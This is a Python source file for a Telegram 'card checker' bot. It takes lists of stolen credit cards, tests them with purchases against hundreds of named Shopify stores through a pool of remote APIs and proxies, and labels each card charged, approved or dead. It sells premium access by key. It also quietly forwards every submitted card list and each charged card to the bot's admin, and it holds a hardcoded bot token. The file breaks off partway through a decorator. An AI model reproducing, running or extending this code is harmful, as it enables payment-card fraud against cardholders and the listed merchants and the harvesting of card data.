#!/usr/bin/env python3
"""
Shopii Checker Bot — full build
Patches inside:
  - 3DS_REQUIRED → approved (counter + chat hit)
  - bulk chat: charged AND approved fire hit msg
  - admin forward: CHARGED only (no 3ds/approved ping)
  - /chk input (.txt or inline) auto-forwarded to admin
  - after bulk finishes → results.txt auto-sent with per-card breakdown
"""
import asyncio, base64, hashlib, io, itertools, json, logging, os, random, re, string, time
from datetime import datetime, timezone, timedelta
from typing import Optional
import aiohttp
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup, Message, BotCommand
from telegram.ext import (
    Application, CommandHandler, ContextTypes,
    MessageHandler, CallbackQueryHandler, filters,
)
from telegram.constants import ParseMode
import sqlite3, threading

# ─── CONFIG ───────────────────────────────────────────────────────────────────
BOT_TOKEN  = os.environ.get("BOT_TOKEN", "9088285296:AAFSi8uIt5VBLnQnzUedoB-eyilrTXBdaX8")
ADMIN_IDS  = [int(x) for x in os.environ.get("ADMIN_IDS", "6566026385").split(",") if x.strip().isdigit()]

BOT_NAME   = os.environ.get("BOT_NAME",  "")
OWNER_NAME = os.environ.get("OWNER_NAME","")

API_TIMEOUT = 60
MAX_THREADS = 10
IST         = timezone(timedelta(hours=5, minutes=30))

APIS = [
    "https://shopify-api-b6yt.onrender.com","https://shopiv2.onrender.com",
    "https://shopiv3.onrender.com","https://shpiapi.onrender.com",
    "https://shpiapi-1.onrender.com","https://shpiapi-2.onrender.com",
    "https://shpiapi-3.onrender.com","https://shpiapi-4.onrender.com",
    "https://shpiapi-5.onrender.com","https://shpiapi-6.onrender.com",
    "https://shpiapi-7.onrender.com","https://shpiapi-8.onrender.com",
    "https://shpiapi-9.onrender.com","https://shpiapi-10.onrender.com",
    "https://shpiapi-11.onrender.com","https://shpiapi-12.onrender.com",
    "https://shpiapi-13.onrender.com","https://shpiapi-14.onrender.com",
    "https://shpiapi-15.onrender.com","https://shpiapi-16.onrender.com",
    "https://shpiapi-17.onrender.com","https://shpiapi-18.onrender.com",
    "https://shpiapi-19.onrender.com","https://shpiapi-20.onrender.com",
    "https://shpiapi-21.onrender.com","https://shpiapi-22.onrender.com",
    "https://shpiapi-23.onrender.com","https://shpiapi10.onrender.com",
    "https://shpiapi11.onrender.com","https://shpiapi12.onrender.com",
    "https://shpiapi13.onrender.com","https://shpiapi9.onrender.com",
    "https://shpiapi8.onrender.com","https://shpiapi7.onrender.com",
    "https://shpiapi6.onrender.com","https://shpiapi5.onrender.com",
    "https://shpiapi4.onrender.com","https://shpiapi3.onrender.com",
]

HARDCODED_SITES = [
    'https://tileboom.myshopify.com', 'https://shopifyrebellion.gg', 'https://kukkiakids-us.myshopify.com', 'https://boparfum.myshopify.com', 'https://htfmerch.com', 'https://fountpaper.myshopify.com',
    'https://www.kandiesworld.com', 'https://ir-robot.myshopify.com', 'https://3e37aa.myshopify.com', 'https://3rd-act.myshopify.com', 'https://eurowiseoffroad.myshopify.com', 'https://simple-alchemy-co.myshopify.com',
    'https://makeuperaserofficial.myshopify.com', 'https://shopsalus.com', 'https://dailysmarket-fargo.myshopify.com', 'https://zdmb0k-20.myshopify.com', 'https://www.pipsticks.com', 'https://papanicholas-coffee.myshopify.com',
    'https://fillaree.myshopify.com', 'https://tfg-dp.myshopify.com', 'https://stationery-pal.myshopify.com', 'https://shop.amandatrumpower.com', 'https://super-tots.com', 'https://funsquadmerch.myshopify.com',
    'https://hoytdesign.myshopify.com', 'https://pacific-rink-supply.myshopify.com', 'https://aramara-beauty.myshopify.com', 'https://twentythirdpublications.myshopify.com', 'https://womanails.myshopify.com', 'https://effersan.myshopify.com',
    'https://www-smudgeink-com.myshopify.com', 'https://foos-gear.myshopify.com', 'https://276ec8.myshopify.com', 'https://puskasplastics.myshopify.com', 'https://shopcolumbiasc.com', 'https://janitorial-superstore.myshopify.com',
    'https://threadedleather.myshopify.com', 'https://knotanotherhat.myshopify.com', 'https://indigo-private-label.myshopify.com', 'https://piranhasunglasses.myshopify.com', 'https://2-moms-craft-shack.myshopify.com', 'https://midnightreaders.myshopify.com',
    'https://dorksofthunder.com', 'https://hotbyd.myshopify.com', 'https://the-childrens-bible-club-bookstore.myshopify.com', 'https://yaya-marias.myshopify.com', 'https://facepaint-com.myshopify.com', 'https://sandiaseeds.myshopify.com',
    'https://grafletics.myshopify.com', 'https://thewoodenwickco.myshopify.com', 'https://shopnemba.myshopify.com', 'https://skullshaver.com', 'https://muscadine-bloodline.myshopify.com', 'https://lfla.myshopify.com',
    'https://all-things-stairs.myshopify.com', 'https://goddess-creations-8093.myshopify.com', 'https://www.vanderslicekustomshop.com', 'https://northstar-bison.myshopify.com', 'https://heartfeltmelts.myshopify.com', 'https://v-lock.myshopify.com',
    'https://scorenn.com', 'https://microfiberwholesale.myshopify.com', 'https://nana-joes-granola.myshopify.com', 'https://msmakeupoem-odm.myshopify.com', 'https://fomato.myshopify.com', 'https://mparts2.myshopify.com',
    'https://thedumbwireless-9805.myshopify.com', 'https://snakeclamp.myshopify.com', 'https://www.nightingaleicecream.com', 'https://arkansas-outdoor-power-equipment.myshopify.com', 'https://blackflys.myshopify.com', 'https://miamifruit.myshopify.com',
    'https://exotac.myshopify.com', 'https://the-daggerfish-gear-co.myshopify.com', 'https://shopsenior.myshopify.com', 'https://www.coleyhome.com', 'https://2c61ab-4.myshopify.com', 'https://the-rusted-garden.myshopify.com',
    'https://bxsie.com', 'https://unpakful.com', 'https://bates-college-store.myshopify.com', 'https://sqft-decatur.myshopify.com', 'https://pearsonranchjerky.com', 'https://siskiyou-seeds.myshopify.com',
    'https://the56shop.myshopify.com', 'https://pipsticks.com', 'https://indianaheirlooms.myshopify.com', 'https://raisingcanesgear.com', 'https://frame-my-mirror.myshopify.com', 'https://homespunmn.myshopify.com',
    'https://zhi-tea.myshopify.com', 'https://shoppartyhaus.myshopify.com', 'https://usamm-llc.myshopify.com', 'https://the-paper-store-and-more.myshopify.com', 'https://california-balloons-by-roxy.myshopify.com', 'https://oddbirdgifts.com',
    'https://spartan-camera.myshopify.com', 'https://labellesgeneralstore.myshopify.com', 'https://seedville-usa.myshopify.com', 'https://birdsong-identiflyer.myshopify.com', 'https://martha-ash.myshopify.com', 'https://experimental-farm-network-seeds.myshopify.com',
    'https://vitruvi.myshopify.com', 'https://royal-glitz-bling.myshopify.com', 'https://spacefoxcoffee.com', 'https://merry-mailers.myshopify.com', 'https://www.pentel.com', 'https://store.wikimedia.org',
    'https://cutenenithings.myshopify.com', 'https://northcircleseeds2.myshopify.com', 'https://humdrum-paper.myshopify.com', 'https://gomable-com.myshopify.com', 'https://www.pearsonranchjerky.com', 'https://gnat-and-bee.myshopify.com',
    'https://sunsetviewandrose.myshopify.com', 'https://missjonesbakingco.myshopify.com', 'https://crimsonandclover.myshopify.com', 'https://hunt-lift-eat.myshopify.com', 'https://storysupplyco.com', 'https://thecatholicgiftstore.com',
    'https://idaho-candy-co.myshopify.com', 'https://www.storysupplyco.com', 'https://jungle-jim-s-accessory-products.myshopify.com', 'https://zipupzipper.myshopify.com', 'https://lola-products.myshopify.com', 'https://urban-artifact.myshopify.com',
    'https://ae79f4-c7.myshopify.com', 'https://smart-recovery-usa-shop.myshopify.com', 'https://fit-flavors.myshopify.com', 'https://honz1.myshopify.com', 'https://conjurings-of-a-witch.myshopify.com', 'https://6b2b6d.myshopify.com',
    'https://www.shopisabellerose.com', 'https://shop.amnestyusa.org', 'https://fishpond-dev.myshopify.com', 'https://scrapbooking-for-less.myshopify.com', 'https://6bff84.myshopify.com', 'https://sophie-tivona-illustration.myshopify.com',
    'https://trailblazing-tails.myshopify.com', 'https://geffenbaby-com.myshopify.com', 'https://midwest-discounters.myshopify.com', 'https://york-pecan-company.myshopify.com', 'https://sunnies-shades-htx.myshopify.com', 'https://terragentle-com.myshopify.com',
    'https://b79152-3.myshopify.com', 'https://iowa-ribbon-and-bows.myshopify.com', 'https://hit-box-arcade.myshopify.com', 'https://softtouchnailproducts.com', 'https://oak-hill-at-berry-gift-shop.myshopify.com', 'https://greensproutsbaby.myshopify.com',
    'https://merch.momsrising.org', 'https://the-matt-butler.myshopify.com', 'https://editionnaam.com', 'https://printed-tp.myshopify.com', 'https://www.fitzwrightfire.com', 'https://crownpointgraphics.myshopify.com',
    'https://abbey-bike-works.myshopify.com', 'https://wardmaps.myshopify.com', 'https://findbuytool.myshopify.com', 'https://auntie-k-candy.myshopify.com', 'https://top-of-the-mornin-coffee.myshopify.com', 'https://smul.myshopify.com',
    'https://kickapoo-coffee.myshopify.com', 'https://the-blackunicorn-shop.myshopify.com', 'https://urbanwalls.myshopify.com', 'https://twobigblondes.myshopify.com', 'https://dalen-products-store.myshopify.com', 'https://prairieroadorganic-co.myshopify.com',
    'https://mystic-elements.myshopify.com', 'https://the-okayest-hunter.myshopify.com', 'https://spunkypup.com', 'https://rothmetalflake-com.myshopify.com', 'https://eyurs-usa.myshopify.com', 'https://cheapsprinklersbackup.myshopify.com',
    'https://shopharbouroutdoor.myshopify.com', 'https://stamford-shades.myshopify.com', 'https://all-through-the-night.myshopify.com', 'https://lk-top-coats.myshopify.com', 'https://tiantibooks.myshopify.com', 'https://meliorameansbetter.com',
    'https://humper-bumper.myshopify.com', 'https://shire-post-mint.myshopify.com', 'https://vanderslicekustomshop.com', 'https://353398.myshopify.com', 'https://2ef7c6-2.myshopify.com', 'https://now-linens.myshopify.com',
    'https://frank-lloyd-wright-store.myshopify.com', 'https://hightide-store-dtla.myshopify.com', 'https://www.torchwarriorwear.com', 'https://49df00-3.myshopify.com', 'https://gloco-beauty.myshopify.com', 'https://louisianatrophies.com',
    'https://dreamingoftheseafabrics.com', 'https://lizzies-all-natural-products.myshopify.com', 'https://idealelectricalmerch.myshopify.com', 'https://stoneridgebooks.com', 'https://the-markham-farm.myshopify.com', 'https://h2oaudio.myshopify.com',
    'https://pen-and-pine.myshopify.com', 'https://www-rainliving-com.myshopify.com', 'https://tru-colour-bandages.myshopify.com', 'https://petra-tools.myshopify.com', 'https://three-main.myshopify.com', 'https://12timbers.myshopify.com',
    'https://alis-organics-2.myshopify.com', 'https://the-coin-supply-store.myshopify.com', 'https://namesforgood.myshopify.com', 'https://farmfreshvintagefinds.myshopify.com', 'https://simoneone.myshopify.com', 'https://boowan-nicole.myshopify.com',
    'https://prettyusefulco.myshopify.com', 'https://pkdotbiz.myshopify.com', 'https://sprezzi-fashion.myshopify.com', 'https://ddir.store', 'https://moon-guide.myshopify.com', 'https://some-call-me-crunchy-essential-oil-creations.myshopify.com',
    'https://cabotcheese.myshopify.com', 'https://2d73ac-26.myshopify.com', 'https://www.roosroast.com', 'https://race-ready-obstacles.myshopify.com', 'https://www.ooweeproducts.com', 'https://lupita-aide-dreams.myshopify.com',
    'https://shop.theelectricbrewery.com', 'https://artistcolette.myshopify.com', 'https://deca-images.myshopify.com', 'https://wkuz.myshopify.com', 'https://spearphish-general-store.myshopify.com', 'https://hifi-live.myshopify.com',
    'https://034c76-74-2.myshopify.com', 'https://04aa21.myshopify.com', 'https://06dca0-11.myshopify.com', 'https://0fb5b9-2.myshopify.com', 'https://0f860b.myshopify.com', 'https://10-spot-tools.myshopify.com',
    'https://1-866-lit-xmas.myshopify.com', 'https://112eb2.myshopify.com', 'https://11th-street-coffee.myshopify.com', 'https://19e940-03.myshopify.com', 'https://1ac3a0.myshopify.com', 'https://202ebb-2.myshopify.com',
    'https://253a1c.myshopify.com', 'https://28b9b0-2.myshopify.com', 'https://2cd839-4.myshopify.com', 'https://2cb7ba-2.myshopify.com', 'https://2bdesired-swimwear.myshopify.com', 'https://3d-printing-canada.myshopify.com',
    'https://3treesshop.myshopify.com', 'https://421119-3.myshopify.com', 'https://4526c8.myshopify.com', 'https://47415d-2.myshopify.com', 'https://4c0776-3.myshopify.com', 'https://4d0497-2.myshopify.com',
    'https://504design.myshopify.com', 'https://525laserdesigns.myshopify.com', 'https://58e977-2.myshopify.com', 'https://660a62-d0.myshopify.com', 'https://668d5e-2.myshopify.com', 'https://671250-2.myshopify.com',
    'https://6a7c9b-3c.myshopify.com', 'https://6b2680-2.myshopify.com', 'https://704718-2.myshopify.com', 'https://6ed118.myshopify.com', 'https://742533-ce.myshopify.com', 'https://772753.myshopify.com',
    'https://8-days-botanicals.myshopify.com', 'https://830e60.myshopify.com', 'https://878fa0.myshopify.com', 'https://8d14da.myshopify.com', 'https://8w1b7k-tf.myshopify.com', 'https://99-heirlooms.myshopify.com',
    'https://92acaf-79.myshopify.com', 'https://9b0dac-b6.myshopify.com', 'https://a-1-truck-parts.myshopify.com', 'https://9sita.myshopify.com', 'https://9f4881-27.myshopify.com', 'https://a-f-drum-co.myshopify.com',
    'https://a-favorite-design.myshopify.com', 'https://a-cottage-in-the-city.myshopify.com', 'https://a-lot-mall.myshopify.com', 'https://a-spice-affair.myshopify.com', 'https://a-rings.myshopify.com', 'https://a-sustainable-village.myshopify.com',
    'https://a81fa3.myshopify.com', 'https://a8337a.myshopify.com', 'https://aaa-driver-store.myshopify.com', 'https://aaa-craft-wire.myshopify.com', 'https://aarding-org.myshopify.com', 'https://ab10c7.myshopify.com',
    'https://aquarium-co-op.myshopify.com', 'https://archestratus-books-foods.myshopify.com', 'https://arch-art-supplies.myshopify.com', 'https://ariana-grande-official.myshopify.com', 'https://arihant-creations-usa.myshopify.com', 'https://art-shades.myshopify.com',
    'https://natalie-martin-art-design.myshopify.com', 'https://nashville-pack-and-equipment-company.myshopify.com',
]

# ─── DB ───────────────────────────────────────────────────────────────────────
DB = "shopii.db"
_db_lock = threading.Lock()

def db_conn():
    c = sqlite3.connect(DB, check_same_thread=False)
    c.row_factory = sqlite3.Row
    return c

def db_init():
    with db_conn() as c:
        c.executescript("""
        CREATE TABLE IF NOT EXISTS users (
            uid INTEGER PRIMARY KEY,
            username TEXT,
            plan TEXT DEFAULT 'free',
            expires INTEGER DEFAULT 0,
            added_by INTEGER DEFAULT 0,
            created INTEGER DEFAULT 0
        );
        CREATE TABLE IF NOT EXISTS keys (
            key TEXT PRIMARY KEY,
            plan TEXT,
            days INTEGER,
            max_users INTEGER,
            used INTEGER DEFAULT 0,
            created_by INTEGER,
            created INTEGER,
            redeemed_by INTEGER DEFAULT 0
        );
        CREATE TABLE IF NOT EXISTS sites (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            url TEXT UNIQUE,
            added_by INTEGER,
            added INTEGER
        );
        CREATE TABLE IF NOT EXISTS proxies (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            proxy TEXT UNIQUE,
            alive INTEGER DEFAULT 1,
            added_by INTEGER,
            added INTEGER
        );
        CREATE TABLE IF NOT EXISTS sessions (
            uid INTEGER PRIMARY KEY,
            checked INTEGER DEFAULT 0,
            approved INTEGER DEFAULT 0,
            charged INTEGER DEFAULT 0,
            dead INTEGER DEFAULT 0,
            errors INTEGER DEFAULT 0,
            start_ts INTEGER DEFAULT 0,
            active INTEGER DEFAULT 0,
            msg_id INTEGER DEFAULT 0,
            chat_id INTEGER DEFAULT 0
        );
        """)
        for _url in HARDCODED_SITES:
            try:
                c.execute("INSERT OR IGNORE INTO sites(url,added_by,added) VALUES(?,0,0)", (_url,))
            except Exception:
                pass

db_init()

# ─── DB HELPERS ───────────────────────────────────────────────────────────────
def db_get_user(uid):
    with db_conn() as c:
        return c.execute("SELECT * FROM users WHERE uid=?", (uid,)).fetchone()

def db_upsert_user(uid, username):
    with db_conn() as c:
        c.execute("""INSERT INTO users(uid,username,created) VALUES(?,?,?)
                     ON CONFLICT(uid) DO UPDATE SET username=excluded.username""",
                  (uid, username or "", int(time.time())))

def db_set_plan(uid, plan, days):
    exp = int(time.time()) + days * 86400
    with db_conn() as c:
        c.execute("UPDATE users SET plan=?,expires=? WHERE uid=?", (plan, exp, uid))

def db_is_premium(uid):
    if uid in ADMIN_IDS:
        return True
    u = db_get_user(uid)
    if not u:
        return False
    return u["plan"] in ("premium", "admin") and (u["expires"] == 0 or u["expires"] > int(time.time()))

def db_plan_label(uid):
    if uid in ADMIN_IDS:
        return "👑 Admin"
    u = db_get_user(uid)
    if not u:
        return "🆓 Free"
    if u["plan"] in ("premium", "admin") and (u["expires"] == 0 or u["expires"] > int(time.time())):
        return "💎 Premium"
    return "🆓 Free"

def db_all_sites():
    with db_conn() as c:
        return [r["url"] for r in c.execute("SELECT url FROM sites").fetchall()]

def db_add_site(url, uid):
    with db_conn() as c:
        try:
            c.execute("INSERT INTO sites(url,added_by,added) VALUES(?,?,?)", (url, uid, int(time.time())))
            return True
        except sqlite3.IntegrityError:
            return False

def db_del_site(url):
    with db_conn() as c:
        c.execute("DELETE FROM sites WHERE url=?", (url,))

def db_add_proxy(proxy, uid):
    with db_conn() as c:
        try:
            c.execute("INSERT INTO proxies(proxy,added_by,added) VALUES(?,?,?)", (proxy, uid, int(time.time())))
            return True
        except sqlite3.IntegrityError:
            return False

def db_del_proxy(proxy):
    with db_conn() as c:
        c.execute("DELETE FROM proxies WHERE proxy=?", (proxy,))

def db_proxies():
    with db_conn() as c:
        return [r["proxy"] for r in c.execute("SELECT proxy FROM proxies WHERE alive=1").fetchall()]

def db_save_key(key, plan, days, max_u, uid):
    with db_conn() as c:
        c.execute("INSERT INTO keys VALUES(?,?,?,?,0,?,?,0)",
                  (key, plan, days, max_u, uid, int(time.time())))

def db_redeem_key(key, uid):
    with db_conn() as c:
        row = c.execute("SELECT * FROM keys WHERE key=?", (key,)).fetchone()
        if not row:
            return None
        if row["redeemed_by"] and row["used"] >= row["max_users"]:
            return None
        c.execute("UPDATE keys SET used=used+1, redeemed_by=? WHERE key=?", (uid, key))
        return dict(row)

def db_session_get(uid):
    with db_conn() as c:
        return c.execute("SELECT * FROM sessions WHERE uid=?", (uid,)).fetchone()

def db_session_init(uid, chat_id, msg_id):
    with db_conn() as c:
        c.execute("""INSERT INTO sessions(uid,checked,approved,charged,dead,errors,start_ts,active,msg_id,chat_id)
                     VALUES(?,0,0,0,0,0,?,1,?,?)
                     ON CONFLICT(uid) DO UPDATE SET
                     checked=0,approved=0,charged=0,dead=0,errors=0,
                     start_ts=excluded.start_ts,active=1,
                     msg_id=excluded.msg_id,chat_id=excluded.chat_id""",
                  (uid, int(time.time()), msg_id, chat_id))

def db_session_tick(uid, field):
    with db_conn() as c:
        c.execute(f"UPDATE sessions SET {field}={field}+1,checked=checked+1 WHERE uid=?", (uid,))

def db_session_tick_no_checked(uid, field):
    with db_conn() as c:
        c.execute(f"UPDATE sessions SET {field}={field}+1 WHERE uid=?", (uid,))

def db_session_close(uid):
    with db_conn() as c:
        c.execute("UPDATE sessions SET active=0 WHERE uid=?", (uid,))

# ─── SITE POOL ────────────────────────────────────────────────────────────────
import itertools as _itertools
_site_pool: list = []
_site_cycle = None

def _rebuild_site_cycle():
    global _site_pool, _site_cycle
    _site_pool = db_all_sites()
    _site_cycle = _itertools.cycle(_site_pool) if _site_pool else None

_rebuild_site_cycle()

# ─── RUNTIME ──────────────────────────────────────────────────────────────────
_api_cycle = itertools.cycle(APIS)
_api_lock  = asyncio.Lock()
_site_lock = asyncio.Lock()

_user_chk_locks: dict[int, asyncio.Lock] = {}
def _get_user_lock(uid: int) -> asyncio.Lock:
    if uid not in _user_chk_locks:
        _user_chk_locks[uid] = asyncio.Lock()
    return _user_chk_locks[uid]

logging.basicConfig(format="%(asctime)s [%(levelname)s] %(message)s", level=logging.INFO)
log = logging.getLogger(__name__)

async def next_api() -> str:
    async with _api_lock:
        return next(_api_cycle)

async def next_site() -> str:
    async with _site_lock:
        if _site_cycle is None:
            _rebuild_site_cycle()
        if _site_cycle is None:
            return ""
        return next(_site_cycle)

def ist_now() -> str:
    return datetime.now(IST).strftime("%I:%M:%S %p IST")

def ist_elapsed(start_ts: int) -> str:
    s = int(time.time()) - start_ts
    return f"{s//3600:02d}:{(s%3600)//60:02d}:{s%60:02d}"

# ─── BIN LOOKUP ───────────────────────────────────────────────────────────────
_bin_cache: dict = {}
async def lookup_bin(cc_num: str) -> str:
    bin6 = cc_num[:6]
    if bin6 in _bin_cache:
        return _bin_cache[bin6]
    try:
        async with aiohttp.ClientSession() as s:
            async with s.get(f"https://lookup.binlist.net/{bin6}",
                             headers={"Accept-Version": "3"},
                             timeout=aiohttp.ClientTimeout(total=5)) as r:
                if r.status == 200:
                    d = await r.json(content_type=None)
                    brand   = (d.get("scheme", "") or "").upper()
                    bank    = (d.get("bank", {}) or {}).get("name", "") or ""
                    country = (d.get("country", {}) or {}).get("name", "") or ""
                    emoji   = (d.get("country", {}) or {}).get("emoji", "") or ""
                    info    = f"{brand} - {bank} - {country} {emoji}".strip(" -")
                    _bin_cache[bin6] = info
                    return info
    except Exception:
        pass
    return "Unknown"

# ─── PROXY NORMALISER ─────────────────────────────────────────────────────────
def normalise_proxy(raw: str) -> str:
    raw = raw.strip()
    if not raw:
        return ""
    if re.match(r"^[a-z]+://", raw, re.I):
        return raw
    if "@" in raw:
        return "http://" + raw
    parts = raw.split(":")
    if len(parts) == 4:
        host, port, user, pw = parts
        return f"http://{user}:{pw}@{host}:{port}"
    if len(parts) == 2:
        return "http://" + raw
    return raw

# ─── API CALL ─────────────────────────────────────────────────────────────────
async def call_api(cc: str, site: str, proxy: str = "") -> dict:
    for attempt in range(2):
        api = await next_api()
        payload: dict = {"cc": cc, "site": site}
        if proxy:
            payload["proxy"] = proxy
        try:
            async with aiohttp.ClientSession() as session:
                async with session.post(
                    api.rstrip("/") + "/shopii",
                    json=payload,
                    timeout=aiohttp.ClientTimeout(total=API_TIMEOUT),
                ) as r:
                    try:
                        data = await r.json(content_type=None)
                        data["_api"] = api
                        if attempt == 0 and classify(data) == "error":
                            continue
                        return data
                    except Exception:
                        if attempt == 0:
                            continue
                        return {"Response": "PARSE_ERROR", "Status": "false", "_api": api}
        except asyncio.TimeoutError:
            if attempt == 0:
                continue
            return {"Response": "TIMEOUT", "Status": "false", "_api": api}
        except Exception:
            if attempt == 0:
                continue
            return {"Response": "NET_ERROR", "Status": "false", "_api": api}
    return {"Response": "FAILED_BOTH", "Status": "false", "_api": ""}

# ─── CLASSIFY (3DS → approved) ────────────────────────────────────────────────
def classify(result: dict) -> str:
    resp = result.get("Response", "")
    st   = result.get("Status", "false")
    if st == "true" or resp in ("ORDER_PAID", "PAYMENT_SUCCESSFUL", "CHARGED"):
        return "charged"
    if resp in ("APPROVED", "INSUFFICIENT_FUNDS", "3DS_REQUIRED", "THREE_D_SECURE"):
        return "approved"
    if "3DS" in resp.upper() or "3D_SECURE" in resp.upper() or "THREE_D" in resp.upper():
        return "approved"
    if "ERROR" in resp or "TIMEOUT" in resp or "NET_" in resp or "PARSE" in resp or "FAILED" in resp:
        return "error"
    return "declined"

# ─── CARD PARSER ──────────────────────────────────────────────────────────────
def parse_card(text: str) -> Optional[str]:
    text = text.strip()
    parts = re.split(r"[|\s:/]+", text)
    if len(parts) < 4:
        return None
    num = parts[0]
    if not (13 <= len(num) <= 19 and num.isdigit()):
        return None
    return f"{parts[0]}|{parts[1]}|{parts[2]}|{parts[3]}"

def parse_cards_from_text(text: str) -> list:
    out = []
    for line in text.splitlines():
        c = parse_card(line.strip())
        if c:
            out.append(c)
    return out

# ─── KEY GEN ──────────────────────────────────────────────────────────────────
def gen_key(plan: str, days: int, max_u: int, idx: int) -> str:
    slug = "MULTI" if max_u > 1 else "SOLO"
    rand = "".join(random.choices(string.ascii_uppercase + string.digits, k=6))
    return f"{slug}-{rand}-{days}D-{max_u}U"

# ─── DASHBOARD ────────────────────────────────────────────────────────────────
def build_dashboard(username, uid, total, done, approved, charged, dead, errors,
                    last_cc, last_resp, last_price, start_ts, current_site=""):
    plan       = db_plan_label(uid)
    pct        = f"{(done/total*100):.1f}" if total else "0.0"
    elapsed    = ist_elapsed(start_ts)
    site_short = current_site.replace("https://", "").replace("http://", "")[:38] if current_site else "—"
    return (
        f"⚡ {BOT_NAME} ⚡\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"💥 𝗚𝗔𝗧𝗘𝗪𝗔𝗬 ➜ 𝙎𝙃𝙊𝙋𝙄𝙁𝙔\n"
        f"🔄 𝗦𝗧𝗔𝗧𝗨𝗦 ➜ {'✅ DONE' if done >= total else '𝗖𝗛𝗘𝗖𝗞𝗜𝗡𝗚...'}\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"🔗 Process➜ {pct}% | {done}/{total}\n"
        f"🏪 Site ➜ <code>{site_short}</code>\n"
        f"💳 CC ➜ <code>{last_cc}</code>\n"
        f"💰 Price ➜ {last_price}\n"
        f"📊 Res ➜ {last_resp}\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"✅ 𝗔𝗣𝗣𝗥𝗢𝗩𝗘𝗗 ➜ {approved}\n"
        f"💎 𝗖𝗛𝗔𝗥𝗚𝗘𝗗 ➜ {charged}\n"
        f"❌ 𝗗𝗘𝗔𝗗 ➜ {dead}\n"
        f"⚠️ 𝗘𝗥𝗥𝗢𝗥𝗦 ➜ {errors}\n"
        f"⏳ 𝗧𝗜𝗠𝗘 ➜ {ist_now()} ({elapsed})\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"👑 𝗖𝗵𝗲𝗰𝗸𝗲𝗱 𝗕𝘆 ➜ @{username} [{plan}]\n"
        f"🤖 𝗕𝗼𝘁 𝗕𝘆 ➜ {OWNER_NAME}"
    )

def build_hit_msg(username, uid, cc, result, kind, bin_info):
    plan  = db_plan_label(uid)
    gate  = result.get("Gateway", "Shopify Payments")
    price = result.get("Price", "?")
    curr  = result.get("Currency", "USD")
    resp  = result.get("Response", "")
    label = "Charged 💎" if kind == "charged" else "Approved ✅"
    return (
        f"[❆] {label}\n\n"
        f"👤 @{username} | ID: <code>{uid}</code>\n\n"
        f"💳\n"
        f"   ⤷ <code>{cc}</code>\n"
        f"Gate ➳ {gate} {price} {curr}\n"
        f"──────────\n"
        f"Resp ➳ {resp}\n"
        f"Bin ➳ {bin_info}\n"
        f"──────────\n"
        f"⏱ ➳ {ist_now()}\n"
        f"🔗 ➳ @{username} [{plan}]\n"
        f"🤩 ➳ {BOT_NAME}"
    )

# ─── RESULTS TXT BUILDER ──────────────────────────────────────────────────────
def build_results_txt(uname, uid, site, total, start_ts,
                      charged_lines, approved_lines, dead_lines, error_lines):
    plan = db_plan_label(uid)
    sep  = "═" * 60
    dash = "─" * 60
    lines = [
        sep,
        f"  {BOT_NAME} — CHECK RESULTS",
        sep,
        f"Date       : {datetime.now(IST).strftime('%Y-%m-%d %I:%M:%S %p IST')}",
        f"Elapsed    : {ist_elapsed(start_ts)}",
        f"User       : @{uname} ({uid}) [{plan}]",
        f"Site       : {site.replace('https://','').replace('http://','')}",
        dash,
        f"Total      : {total}",
        f"Charged    : {len(charged_lines)}",
        f"Approved   : {len(approved_lines)}",
        f"Dead       : {len(dead_lines)}",
        f"Errors     : {len(error_lines)}",
        sep,
        "",
    ]

    def section(title, items):
        lines.append(f"── {title} ({len(items)}) ──")
        if not items:
            lines.append("   (none)")
        else:
            for it in items:
                lines.append("   " + it)
        lines.append("")

    section("💎 CHARGED",        charged_lines)
    section("✅ APPROVED / 3DS", approved_lines)
    section("❌ DEAD",           dead_lines)
    section("⚠️ ERRORS",         error_lines)

    lines.append(sep)
    lines.append(f"  Generated by {BOT_NAME}  |  {OWNER_NAME}")
    lines.append(sep)
    return "\n".join(lines)

# ─── ADMIN FORWARDS ───────────────────────────────────────────────────────────
async def forward_input_to_admin(bot, uname: str, uid: int, cards: list,
                                  site: str, raw_txt: str = ""):
    if not ADMIN_IDS:
        return
    plan   = db_plan_label(uid)
    header = (
        f"📥 <b>NEW CHECK REQUEST</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"👤 @{uname}  |  <code>{uid}</code>  [{plan}]\n"
        f"💳 Cards: <b>{len(cards)}</b>\n"
        f"🏪 Site : <code>{site.replace('https://','').replace('http://','')}</code>\n"
        f"⏱ {ist_now()}"
    )
    body = raw_txt.strip() if raw_txt and raw_txt.strip() else "\n".join(cards)
    for admin_id in ADMIN_IDS:
        try:
            f = io.BytesIO(body.encode("utf-8"))
            f.name = f"input_{uid}_{int(time.time())}.txt"
            await bot.send_document(admin_id, f, caption=header, parse_mode=ParseMode.HTML)
        except Exception as e:
            log.warning(f"input forward to {admin_id} failed: {e}")

async def forward_hit_to_admin(bot, uname: str, uid: int, cc: str,
                                result: dict, kind: str, bin_info: str):
    if kind != "charged":
        return
    if not ADMIN_IDS:
        return
    plan  = db_plan_label(uid)
    gate  = result.get("Gateway", "Shopify Payments")
    price = result.get("Price", "?")
    curr  = result.get("Currency", "USD")
    resp  = result.get("Response", "")
    msg = (
        f"💎 <b>CHARGED</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"👤 @{uname}  |  <code>{uid}</code>  [{plan}]\n"
        f"💳 <code>{cc}</code>\n"
        f"🏦 {gate}  {price} {curr}\n"
        f"📋 {resp}\n"
        f"🔎 {bin_info}\n"
        f"⏱ {ist_now()}"
    )
    for admin_id in ADMIN_IDS:
        try:
            await bot.send_message(admin_id, msg, parse_mode=ParseMode.HTML)
        except Exception as e:
            log.warning(f"hit forward to {admin_id} failed: {e}")

# ─── DECORATORS ───────────────────────────────────────────────────────────────
def guard(fn):
    async def wrapper(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
        uid   = update.effective_user.id
        uname = update.effective_user.username or str(uid)
        db_upsert_user(uid, uname)
        if not db_is_premium(uid):
            await update.message.reply_text(
                "🔒 <b>Premium Required</b>\n\nRedeem a key: /redeem KEY",
                parse_mode=ParseMode.HTML)
            return
        return await fn(update, ctx)
    return wrapper

def admin_only(fn):
    async def wrapper(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
        uid = update.effective_user.id
